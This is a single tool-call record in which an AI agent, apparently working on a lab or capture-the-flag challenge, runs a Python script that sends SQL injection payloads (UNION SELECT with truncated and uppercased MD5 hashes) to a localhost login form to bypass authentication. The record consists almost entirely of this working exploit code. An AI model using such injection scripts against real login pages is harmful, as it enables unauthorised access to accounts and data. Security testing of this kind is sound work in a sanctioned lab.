# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\npw='zzz'; m=hashlib.md5(pw.encode()).hexdigest()\ndef post(u,p):\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n# 截断测试：UNION 返回 md5 的前 N 字符，看哪个 N 能成功\nok=False\nfor n in range(4,33):\n    u=\"xxx' UNION SELECT LEFT(md5('zzz'),{})-- -\".format(n)\n    b=post(u,pw)\n    if 'Success' in b:\n        print('SUCCESS at length',n); ok=True; break\nif not ok: print('no truncation works 4-32')\nprint('upper:', post(\"xxx' UNION SELECT UPPER(md5('zzz'))-- -\", pw))\nprint('upper2:', post(\"xxx' UNION SELECT UPPER(md5('zzz'))-- -\", pw.upper()))\nEOF","timeout":120},"identifier":"truncation_tests"}
```

